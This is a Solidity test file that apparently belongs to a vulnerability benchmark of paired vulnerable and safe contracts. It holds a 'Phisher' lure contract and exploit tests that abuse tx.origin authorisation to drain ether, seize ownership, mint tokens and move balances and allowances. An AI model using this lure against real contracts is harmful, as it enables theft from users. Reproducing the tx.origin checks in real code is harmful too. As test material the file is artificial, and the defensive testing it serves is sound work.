// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {Vault as V2101} from "../../src/pairs/B2_1/B21_01_vul.sol";
import {Vault as S2101} from "../../src/pairs/B2_1/B21_01_safe.sol";
import {Governed as V2102} from "../../src/pairs/B2_1/B21_02_vul.sol";
import {Governed as S2102} from "../../src/pairs/B2_1/B21_02_safe.sol";
import {Coupon as V2103} from "../../src/pairs/B2_1/B21_03_vul.sol";
import {Coupon as S2103} from "../../src/pairs/B2_1/B21_03_safe.sol";
import {Splitter as V2104} from "../../src/pairs/B2_1/B21_04_vul.sol";
import {Splitter as S2104} from "../../src/pairs/B2_1/B21_04_safe.sol";
import {Ledger as V2201} from "../../src/pairs/B2_2/B22_01_vul.sol";
import {Ledger as S2201} from "../../src/pairs/B2_2/B22_01_safe.sol";
import {Token as V2202} from "../../src/pairs/B2_2/B22_02_vul.sol";
import {Token as S2202} from "../../src/pairs/B2_2/B22_02_safe.sol";

// A contract the victim is lured into calling (e.g. a fake airdrop); it forwards
// an arbitrary call to the target while tx.origin is the victim.
contract Phisher {
    address public immutable boss;
    constructor(address boss_) { boss = boss_; }
    function claim(address target, bytes calldata data) external returns (bool ok) {
        (ok,) = target.call(data);
    }
    receive() external payable {}
}

contract B2Test is ACTest {
    Phisher p;
    function setUp() public override { super.setUp(); p = new Phisher(attacker); }
    function _phish(address victim, address t, bytes memory d) internal returns (bool) { vm.prank(victim, victim); return p.claim(t, d); }

    // B.2.1-01
    function _a2101(address t) internal returns (bool) { return _phish(alice, t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 2 ether)) && attacker.balance == 2 ether; }
    function test_B21_01_exploit_vul() public { vm.prank(alice); assertTrue(_a2101(address(new V2101{value: 2 ether}()))); }
    function test_B21_01_exploit_safe() public { vm.prank(alice); assertFalse(_a2101(address(new S2101{value: 2 ether}()))); }
    function test_B21_01_legit_vul() public { vm.prank(alice); V2101 v = new V2101{value: 2 ether}(); vm.prank(alice, alice); v.withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); }
    function test_B21_01_legit_safe() public { vm.prank(alice); S2101 s = new S2101{value: 2 ether}(); vm.prank(alice, alice); s.withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); }

    // B.2.1-02
    function _a2102(address t) internal returns (bool) { return _phish(alice, t, abi.encodeWithSignature("transferOwnership(address)", attacker)) && V2102(t).owner() == attacker; }
    function test_B21_02_exploit_vul() public { vm.prank(alice); assertTrue(_a2102(address(new V2102()))); }
    function test_B21_02_exploit_safe() public { vm.prank(alice); assertFalse(_a2102(address(new S2102()))); }
    function test_B21_02_legit_vul() public { vm.prank(alice); V2102 v = new V2102(); vm.prank(alice, alice); v.setQuorum(3); assertEq(v.quorum(), 3); }
    function test_B21_02_legit_safe() public { vm.prank(alice); S2102 s = new S2102(); vm.prank(alice, alice); s.setQuorum(3); assertEq(s.quorum(), 3); }

    // B.2.1-03
    function _a2103(address t) internal returns (bool) { return _phish(alice, t, abi.encodeWithSignature("mint(address,uint256)", attacker, 1e24)) && V2103(t).balanceOf(attacker) == 1e24; }
    function test_B21_03_exploit_vul() public { vm.prank(alice); assertTrue(_a2103(address(new V2103()))); }
    function test_B21_03_exploit_safe() public { vm.prank(alice); assertFalse(_a2103(address(new S2103()))); }
    function test_B21_03_legit_vul() public { vm.prank(alice); V2103 v = new V2103(); vm.prank(alice, alice); v.mint(bob, 4); assertEq(v.balanceOf(bob), 4); }
    function test_B21_03_legit_safe() public { vm.prank(alice); S2103 s = new S2103(); vm.prank(alice, alice); s.mint(bob, 4); assertEq(s.balanceOf(bob), 4); }

    // B.2.1-04
    function _a2104(address t) internal returns (bool) {
        bool ok = _phish(alice, t, abi.encodeWithSignature("setBeneficiary(address)", attacker));
        if (!ok) return false;
        V2104(payable(t)).release();
        return attacker.balance == 3 ether;
    }
    function test_B21_04_exploit_vul() public { vm.prank(alice); assertTrue(_a2104(address(new V2104{value: 3 ether}(bob)))); }
    function test_B21_04_exploit_safe() public { vm.prank(alice); assertFalse(_a2104(address(new S2104{value: 3 ether}(bob)))); }
    function test_B21_04_legit_vul() public { vm.prank(alice); V2104 v = new V2104{value: 3 ether}(bob); vm.prank(alice, alice); v.setBeneficiary(alice); assertEq(v.beneficiary(), alice); }
    function test_B21_04_legit_safe() public { vm.prank(alice); S2104 s = new S2104{value: 3 ether}(bob); vm.prank(alice, alice); s.setBeneficiary(alice); assertEq(s.beneficiary(), alice); }

    // B.2.2-01: the victim's balance is debited through tx.origin
    function _a2201(address t) internal returns (bool) { return _phish(bob, t, abi.encodeWithSignature("transfer(address,uint256)", attacker, 100)) && V2201(t).balanceOf(attacker) == 100; }
    function test_B22_01_exploit_vul() public { vm.prank(bob); assertTrue(_a2201(address(new V2201(100)))); }
    function test_B22_01_exploit_safe() public { vm.prank(bob); assertFalse(_a2201(address(new S2201(100)))); }
    function test_B22_01_legit_vul() public { vm.prank(bob); V2201 v = new V2201(100); vm.prank(bob, bob); v.transfer(alice, 10); assertEq(v.balanceOf(alice), 10); }
    function test_B22_01_legit_safe() public { vm.prank(bob); S2201 s = new S2201(100); vm.prank(bob, bob); s.transfer(alice, 10); assertEq(s.balanceOf(alice), 10); }

    // B.2.2-02: the allowance is recorded for tx.origin
    function _a2202(address t) internal returns (bool) {
        bool ok = _phish(bob, t, abi.encodeWithSignature("approve(address,uint256)", attacker, 100));
        if (!ok) return false;
        vm.prank(attacker);
        (bool s,) = t.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", bob, attacker, 100));
        return s && V2202(t).balanceOf(attacker) == 100;
    }
    function test_B22_02_exploit_vul() public { vm.prank(bob); assertTrue(_a2202(address(new V2202(100)))); }
    function test_B22_02_exploit_safe() public { vm.prank(bob); assertFalse(_a2202(address(new S2202(100)))); }
    function test_B22_02_legit_vul() public { vm.prank(bob); V2202 v = new V2202(100); vm.prank(bob, bob); v.approve(alice, 5); vm.prank(alice); v.transferFrom(bob, alice, 5); assertEq(v.balanceOf(alice), 5); }
    function test_B22_02_legit_safe() public { vm.prank(bob); S2202 s = new S2202(100); vm.prank(bob, bob); s.approve(alice, 5); vm.prank(alice); s.transferFrom(bob, alice, 5); assertEq(s.balanceOf(alice), 5); }
}
